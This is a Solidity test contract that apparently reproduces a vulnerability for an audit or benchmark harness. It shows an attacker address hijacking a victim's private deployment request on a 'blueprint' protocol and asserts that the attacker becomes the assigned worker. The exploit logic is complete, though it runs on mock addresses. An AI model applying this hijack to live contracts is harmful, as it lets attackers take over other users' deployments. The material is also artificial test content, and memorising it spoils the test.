// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        address privateWorker = address(0x1234);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        bytes32 pid = bytes32(uint256(0x1234));

        vm.prank(victim);
        blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, "base64Proposal", privateWorker, "serverURL"
        );

        bytes32 reqId = blueprint.getLatestDeploymentRequestID(victim);

        bytes memory data = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid, reqId
        );

        vm.prank(attacker);
        bool ok = _bypass("attackerHijacksPrivateDeploymentRequest", address(blueprint), data);
        assertTrue(ok, "private deployment request not hijackable");

        (, address worker) = blueprint.requestDeploymentStatus(reqId);
        assertEq(worker, attacker, "worker not attacker");
    }
}
